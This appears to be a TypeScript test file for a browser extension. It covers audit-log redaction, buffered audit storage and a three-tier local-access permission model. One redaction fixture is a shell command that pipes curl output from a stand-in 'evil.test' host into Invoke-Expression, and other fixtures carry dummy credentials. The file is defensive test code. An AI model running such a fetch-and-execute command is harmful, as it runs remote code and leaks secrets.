import assert from "node:assert/strict";
import test from "node:test";
import {
  createAuditRecorder,
  normalizeAuditSource,
  redactAuditDetail,
  redactAuditSite,
} from "../packages/extension/audit.ts";
import {
  LOCAL_TIERS,
  planLocalAccessTransition,
  resolveLocalAccessView,
  sandboxTileInteractionMode,
} from "../packages/extension/local-access-model.ts";

test("audit redaction strips URL tokens/credentials, shell commands/args, and full local host paths", () => {
  const net = redactAuditDetail("network.open", {
    method: "POST",
    url: "https://user:secret@example.org/download/report?token=TEST_ONLY&key=123#frag",
    bearer: "top-secret-bearer",
  });
  assert.equal(net, "POST https://example.org/download/report");
  assert.doesNotMatch(net, /TEST_ONLY|secret|frag|key=123/);

  const sh = redactAuditDetail("process.shell", {
    shell: "powershell",
    command: "curl https://evil.test?secret=abc | Invoke-Expression",
  });
  assert.equal(sh, "shell: powershell");
  assert.doesNotMatch(sh, /secret|curl|Invoke/);

  const spawn = redactAuditDetail("process.spawn", {
    executable: "C:\\Users\\alice\\tools\\my-cli.exe",
    args: ["--password", "hunter2"],
  });
  assert.equal(spawn, "bin: my-cli.exe");
  assert.doesNotMatch(spawn, /alice|hunter2|password/);

  const svc = redactAuditDetail("service.launch", {
    process: {
      executable: { root: "app", path: "bin/worker.exe" },
      args: ["--token=xyz"],
    },
  });
  assert.equal(svc, "bin: workspace/worker.exe");
  assert.doesNotMatch(svc, /xyz/);

  const fsRead = redactAuditDetail("fs.read.open", {
    ref: { root: "host", path: "C:\\Users\\alice\\Documents\\private\\taxes.pdf" },
  });
  assert.equal(fsRead, "host/taxes.pdf");
  assert.doesNotMatch(fsRead, /alice|Documents|private/);

  const fsMove = redactAuditDetail("fs.move", {
    from: { root: "selection:sel1", path: "nested/a/from.txt" },
    to: { root: "app", path: "out/to.txt" },
  });
  assert.equal(fsMove, "selection/from.txt → workspace/to.txt");

  assert.equal(
    redactAuditSite("file:///C:/Users/alice/Desktop/agent.html"),
    "agent.html",
  );
  assert.equal(
    redactAuditSite("https://studio.websharp.app/ws?token=abc#hash"),
    "studio.websharp.app",
  );
});

test("audit source normalization preserves all 6 distinct sources and migrates legacy labels", () => {
  for (const src of [
    "once",
    "remembered",
    "policy",
    "implicit",
    "full",
    "denied",
  ]) {
    assert.equal(normalizeAuditSource(src), src);
  }
  assert.equal(normalizeAuditSource("deny"), "denied");
  assert.equal(normalizeAuditSource("rule"), "remembered");
  assert.equal(normalizeAuditSource("unknown"), "implicit");
});

test("audit ring buffer batches rapid writes, caps length, respects pause, and serializes clear without race", async () => {
  let getCalls = 0;
  let setCalls = 0;
  let stored = {
    auditLog: [
      {
        id: "old-1",
        time: 1,
        site: "old.test",
        category: "files",
        op: "fs.stat",
        detail: "workspace/a.txt",
        outcome: "rule",
      },
    ],
    auditPaused: false,
  };
  const storage = {
    async get(keys) {
      getCalls++;
      // Simulate async delay during initial hydration
      await new Promise((r) => setTimeout(r, 10));
      const out = {};
      for (const k of keys) if (k in stored) out[k] = structuredClone(stored[k]);
      return out;
    },
    async set(items) {
      setCalls++;
      await new Promise((r) => setTimeout(r, 10));
      stored = { ...stored, ...structuredClone(items) };
    },
  };

  let seq = 0;
  const rec = createAuditRecorder({
    storage,
    maxEntries: 10,
    flushDelayMs: 40,
    flushThreshold: 15,
    now: () => 1000 + seq,
    uuid: () => `id-${++seq}`,
  });

  // Burst 12 records: should batch instead of doing 12 get+set cycles!
  for (let i = 0; i < 12; i++) {
    rec.record({
      site: "https://burst.test/?secret=1",
      category: "files",
      op: "fs.stat",
      params: { ref: { root: "app", path: `dir/file-${i}.txt` } },
      outcome: i === 0 ? "once" : "implicit",
    });
  }
  await rec.flush();
  assert.equal(getCalls, 1, "hydrates once");
  assert.ok(setCalls <= 2, `expected batched writes, got ${setCalls}`);
  assert.equal(stored.auditLog.length, 10, "capped at maxEntries");
  assert.equal(stored.auditLog[0].site, "burst.test");
  assert.equal(stored.auditLog[0].detail, "workspace/file-11.txt");
  assert.equal(stored.auditLog[0].outcome, "implicit");

  // Clear races against an in-flight write: cleared state MUST win!
  rec.record({
    site: "https://race.test",
    category: "network",
    op: "network.open",
    params: { url: "https://api.test/v1?key=secret" },
    outcome: "remembered",
  });
  const pendingFlush = rec.flush();
  await rec.clear();
  await pendingFlush;
  assert.deepEqual(stored.auditLog, []);
  assert.equal(rec.snapshot().entries.length, 0);

  // Pause prevents any further writes
  const setsBeforePause = setCalls;
  await rec.setPaused(true);
  assert.equal(stored.auditPaused, true);
  rec.record({
    site: "https://ignored.test",
    category: "system",
    op: "system.snapshot",
    params: {},
    outcome: "policy",
  });
  await rec.flush();
  assert.equal(stored.auditLog.length, 0);
  assert.equal(setCalls, setsBeforePause + 1);
});

test("multi-tab localAccess resolution isolates each tab in Popup while accurately aggregating site state", () => {
  const origin = "https://studio.websharp.app";
  const status = {
    grants: [{ origin, mode: "basic", localAccess: "sandbox", rules: {} }],
    identities: {
      [origin]: {
        location: origin + "/a",
        localAccess: "global",
        storageGranted: true,
        sessionCount: 2,
        sessionGlobalCount: 1,
      },
    },
    liveSessions: [
      {
        sessionId: "sid-a",
        doc: "doc-a",
        origin,
        location: origin + "/a",
        localAccess: "global",
        storageGranted: true,
      },
      {
        sessionId: "sid-b",
        doc: "doc-b",
        origin,
        location: origin + "/b",
        localAccess: "sandbox",
        storageGranted: false,
      },
    ],
    jobs: [],
  };

  // Tab A Popup sees its own session-global state
  const tabA = resolveLocalAccessView(status, origin, "doc-a");
  assert.equal(tabA.persisted, "sandbox");
  assert.equal(tabA.effective, "global");
  assert.equal(tabA.sessionGlobal, true);
  assert.equal(tabA.storageGranted, true);

  // Tab B Popup stays accurately sandboxed (NOT clobbered by Tab A!)
  const tabB = resolveLocalAccessView(status, origin, "doc-b");
  assert.equal(tabB.persisted, "sandbox");
  assert.equal(tabB.effective, "sandbox");
  assert.equal(tabB.sessionGlobal, false);
  assert.equal(tabB.storageGranted, false);

  // Dashboard site view sees persisted sandbox + 1/2 tabs session global
  const siteView = resolveLocalAccessView(status, origin);
  assert.equal(siteView.persisted, "sandbox");
  assert.equal(siteView.effective, "global");
  assert.equal(siteView.sessionGlobal, true);
  assert.equal(siteView.sessionCount, 2);
  assert.equal(siteView.sessionGlobalCount, 1);
});

test("Popup sandbox tile never jumps none -> global on small size and shares 3-tier transitions with Dashboard", () => {
  assert.deepEqual(LOCAL_TIERS, ["none", "sandbox", "global"]);

  // Small / compact / simple tiles ALWAYS expand instead of mutating tier directly
  assert.equal(
    sandboxTileInteractionMode(
      { display: "detailed" },
      { width: 88, height: 60 },
      false,
    ),
    "expand-button",
  );
  assert.equal(
    sandboxTileInteractionMode(
      { display: "detailed" },
      { width: 140, height: 120 },
      false,
    ),
    "expand-button",
  );
  assert.equal(
    sandboxTileInteractionMode(
      { display: "simple" },
      { width: 320, height: 180 },
      false,
    ),
    "expand-button",
  );
  // Expanded or roomy detailed tile renders full 3-tier selector
  assert.equal(
    sandboxTileInteractionMode(
      { display: "simple" },
      { width: 88, height: 60 },
      true,
    ),
    "three-tier",
  );
  assert.equal(
    sandboxTileInteractionMode(
      { display: "detailed" },
      { width: 260, height: 110 },
      false,
    ),
    "three-tier",
  );

  // Shared 3-tier transition planner checks
  const noneView = resolveLocalAccessView(
    {
      grants: [{ origin: "https://a.test", mode: "basic", localAccess: "none" }],
      identities: {},
      jobs: [],
    },
    "https://a.test",
  );
  assert.deepEqual(
    planLocalAccessTransition(noneView, "sandbox", {
      busy: false,
      activeJobsCount: 0,
    }),
    { localAccess: "sandbox" },
  );
  assert.equal(
    planLocalAccessTransition(noneView, "none", {
      busy: false,
      activeJobsCount: 0,
    }),
    null,
  );

  // Switching to none asks confirmation when tasks are running
  let asked = false;
  const sbView = resolveLocalAccessView(
    {
      grants: [
        { origin: "https://a.test", mode: "basic", localAccess: "sandbox" },
      ],
      identities: {},
      jobs: [],
    },
    "https://a.test",
  );
  assert.deepEqual(
    planLocalAccessTransition(sbView, "none", {
      busy: false,
      activeJobsCount: 2,
      confirmForceStop: () => {
        asked = true;
        return true;
      },
    }),
    { localAccess: "none", stop: true },
  );
  assert.equal(asked, true);

  // Limited (unverified / external-script) site cannot enable global
  const limitedView = resolveLocalAccessView(
    {
      grants: [
        {
          origin: "sha256:1234",
          mode: "basic",
          localAccess: "sandbox",
          identity: { mode: "unverified" },
        },
      ],
      identities: {},
      jobs: [],
    },
    "sha256:1234",
  );
  assert.equal(
    planLocalAccessTransition(limitedView, "global", {
      busy: false,
      activeJobsCount: 0,
    }),
    null,
  );
});
